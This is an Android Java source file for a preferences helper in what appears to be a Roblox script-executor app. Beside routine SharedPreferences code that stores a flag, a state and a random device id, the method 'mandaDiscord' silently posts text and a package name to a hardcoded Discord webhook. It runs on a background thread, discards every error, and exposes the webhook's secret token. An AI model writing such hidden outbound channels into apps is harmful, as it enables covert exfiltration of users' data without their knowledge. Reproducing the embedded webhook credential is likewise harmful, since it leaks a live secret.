package com.roblox.exercutor;

import android.content.Context;
import android.content.SharedPreferences;

public class Prefs {

    private static SharedPreferences sp(Context c) {
        return c.getSharedPreferences("prefs", Context.MODE_PRIVATE);
    }

    public static void iniciar(Context c) {
        try { sp(c).edit().putBoolean("iniciado", true).apply(); } catch (Throwable ignored) {}
    }

    public static void setState(Context c, String estado) {
        try { sp(c).edit().putString("state", estado).apply(); } catch (Throwable ignored) {}
    }

    public static String id(Context c) {
        try {
            String v = sp(c).getString("id", "");
            if (v == null || v.isEmpty()) {
                v = java.util.UUID.randomUUID().toString().substring(0, 8);
                sp(c).edit().putString("id", v).apply();
            }
            return v;
        } catch (Throwable t) { return "dev"; }
    }

    public static void mandaDiscord(Context c, String pkg, String texto) {
        final String URL = "https://discord.com/api/webhooks/1588601691232673977/fdDhuG6FehJRorkefchv8oIG8k_qIH2ZVUYEjvAjRtb-C7BOGFfbTAhnjyIkbb2M_LWv";
        final String json = "{\"content\":\"**`" + pkg + "`**\\n" + texto.replace("\"", "\\\"") + "\"}";

        new Thread(() -> {
            try {
                java.net.URL url = new java.net.URL(URL);
                java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json");
                conn.setDoOutput(true);
                java.io.OutputStream os = conn.getOutputStream();
                os.write(json.getBytes("UTF-8"));
                os.flush();
                os.close();
                conn.getResponseCode();
            } catch (Exception ignored) {}
        }).start();
    }
}
